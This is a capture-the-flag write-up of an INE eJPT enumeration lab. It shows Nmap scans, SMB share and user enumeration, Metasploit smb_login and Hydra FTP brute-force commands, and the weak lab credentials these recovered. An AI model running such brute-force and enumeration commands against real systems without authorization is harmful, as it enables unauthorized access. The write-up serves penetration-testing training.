# INE eJPT – Assessment Methodologies

## Enumeration – CTF 1

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Assessment Methodologies  
**Module:** Enumeration  
**Lab:** CTF 1  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Flag 1 – Anonymous SMB Share Enumeration
3. Flag 2 – SMB User Enumeration and Password Discovery
4. Flag 3 – FTP Brute Force Attack
5. Flag 4 – SSH Login Banner Enumeration
6. Tools Used
7. Key Takeaways

---

## 1. Overview

The objective of this lab was to perform enumeration against a target machine and identify sensitive information exposed through different network services.

During this assessment, I used Nmap to identify open ports, investigated SMB shares, enumerated SMB users, performed password auditing against exposed services, and inspected the SSH login response.

The assessment consisted of four challenges, each providing a hint that guided the enumeration process.

**Target:**

`target.ine.local`

---

## 2. Flag 1 – Anonymous SMB Share Enumeration

**Hint:**

"There is a Samba share that allows anonymous access. Wonder what is in there!"

### Methodology

I started by performing a quick Nmap scan to identify open ports and running services.

```bash
nmap -F -T4 -sV target.ine.local
```

The scan revealed the following open ports:

- 22 – SSH
- 139 – NetBIOS
- 445 – SMB
- 5554 – Custom service

Since SMB was running on ports 139 and 445, I started by enumerating the available shares.

```bash
smbclient -L //target.ine.local
```

The output revealed two default shares:

- print
- IPC$

However, no interesting share was immediately visible.

I suspected that additional shares might be hidden, so I inspected the available share wordlist:

```bash
cat ~/Desktop/wordlists/shares.txt
```

I then created a Bash script named `shares.sh` to automate the enumeration of possible SMB share names using the wordlist.

I executed the script:

```bash
./shares.sh
```

The enumeration revealed an interesting share:

```text
pubfiles
```

I connected to the discovered share:

```bash
smbclient //target.ine.local/pubfiles
```

After connecting, I listed the available files:

```text
ls
```

I discovered a file named `flag.txt` and downloaded it:

```text
get flag.txt
```

After exiting the SMB client, I inspected the downloaded file:

```bash
cat flag.txt
```

The file revealed the first flag.

<img width="1147" height="310" alt="flag1" src="https://github.com/user-attachments/assets/20388ec0-b0b6-4cf5-9f38-1740df93f184" />

**FLAG 1 – CAPTURED**

---

## 3. Flag 2 – SMB User Enumeration and Password Discovery

**Hint:**

"One of the Samba users has a bad password. Their private share with the same name as their username is at risk."

### Methodology

This hint suggested that I needed to identify valid SMB users and investigate whether any of their accounts used weak passwords.

I started by launching Metasploit:

```bash
msfconsole
```

I created a dedicated workspace for the assessment:

```text
workspace -a smb
```

I configured the global target:

```text
setg RHOSTS target.ine.local
```

Next, I searched for an SMB user enumeration module:

```text
search smb_enumusers
```

I selected and executed the appropriate module.

The enumeration revealed three valid SMB usernames.

I saved the discovered usernames into a file named:

```text
users.txt
```

Next, I searched for an SMB login module:

```text
search smb_login
```

I configured the module using the discovered usernames and a password wordlist:

```text
set USER_FILE /path/to/users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

I executed the module to test the credentials:

```text
run
```

The module successfully identified valid credentials:

```text
Username: josh
Password: purple
```

With the discovered credentials, I connected to Josh's private SMB share:

```bash
smbclient //target.ine.local/josh -U josh
```

I entered the password when prompted:

```text
purple
```

After successful authentication, I listed the available files:

```text
ls
```

I downloaded the second flag:

```text
get flag2.txt
```

Finally, I exited the SMB client and inspected the downloaded file:

```bash
cat flag2.txt
```

The file revealed the second flag.
<img width="1160" height="292" alt="flag2" src="https://github.com/user-attachments/assets/09074b8b-5d8d-4cab-9914-587dc728dd99" />

**FLAG 2 – CAPTURED**

---

## 4. Flag 3 – FTP Brute Force Attack

**Hint:**

"Follow the hint given in the previous flag to uncover this one."

### Methodology

During the initial Nmap scan, I discovered an additional service running on the custom port 5554.

Since the hint suggested following information from the previous challenge, I investigated the FTP service running on this port.

I attempted to connect to the FTP server:

```bash
ftp target.ine.local 5554
```

The service was accessible but required valid authentication credentials.

I decided to perform a password audit using Hydra and the available Metasploit wordlists.

I used the following command:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/unix_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt ftp://target.ine.local:5554
```

The password audit successfully identified valid FTP credentials:

```text
Username: alice
Password: pretty
```

Using the discovered credentials, I connected to the FTP service again:

```bash
ftp target.ine.local 5554
```

I authenticated using:

```text
Username: alice
Password: pretty
```

After successful authentication, I listed the available files:

```ftp
ls
```

I downloaded the third flag:

```ftp
get flag3.txt
```

After exiting the FTP client, I inspected the downloaded file:

```bash
cat flag3.txt
```

The file revealed the third flag.

<img width="1211" height="429" alt="flag3" src="https://github.com/user-attachments/assets/4c47d942-7928-4e5e-8af6-ca2523eee3b6" />

**FLAG 3 – CAPTURED**

---

## 5. Flag 4 – SSH Login Banner Enumeration

**Hint:**

"This is a warning meant to deter unauthorized users from logging in."

### Methodology

During the initial Nmap scan, I identified SSH running on port 22.

This hint suggested that the SSH service might display a login warning or banner containing interesting information.

I attempted to connect to the SSH service using the username provided by the challenge context:

```bash
ssh josh@target.ine.local
```

The SSH connection response displayed the warning message, which revealed the fourth flag.

<img width="1032" height="421" alt="flag4" src="https://github.com/user-attachments/assets/bd00ab2b-217d-48ef-932e-82248d0dcaca" />

**FLAG 4 – CAPTURED**

---

## 6. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service/version detection |
| SMBClient | Enumerating and accessing SMB shares |
| Bash | Automating SMB share enumeration |
| Metasploit | SMB user enumeration and credential testing |
| Hydra | FTP password auditing |
| FTP Client | Connecting to and downloading files from the FTP server |
| SSH Client | Inspecting the SSH login response |
| Linux CLI | Wordlist inspection and local file enumeration |

---

## 7. Key Takeaways

This lab demonstrated several important enumeration techniques used during penetration testing assessments.

- **SMB Share Enumeration:** Identifying accessible and potentially hidden SMB shares.
- **Anonymous SMB Access:** Investigating shares that allow access without authentication.
- **Automated Enumeration:** Using Bash scripts and wordlists to discover shares that are not immediately visible.
- **SMB User Enumeration:** Identifying valid usernames through Metasploit enumeration modules.
- **Credential Discovery:** Performing password audits to identify weak SMB and FTP credentials.
- **FTP Enumeration:** Investigating services running on non-standard ports and accessing files using discovered credentials.
- **SSH Banner Enumeration:** Inspecting login warning messages for potentially exposed information.

These techniques demonstrate how systematic service enumeration can uncover hidden resources, weak credentials, and sensitive information across multiple network services.

---

## Assessment Results

| Metric | Result |
|---|---|
| Total Flags | 4 |
| Captured Flags | 4 |
| Completion Status | Completed |
| Assessment Category | Enumeration |

**4 / 4 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
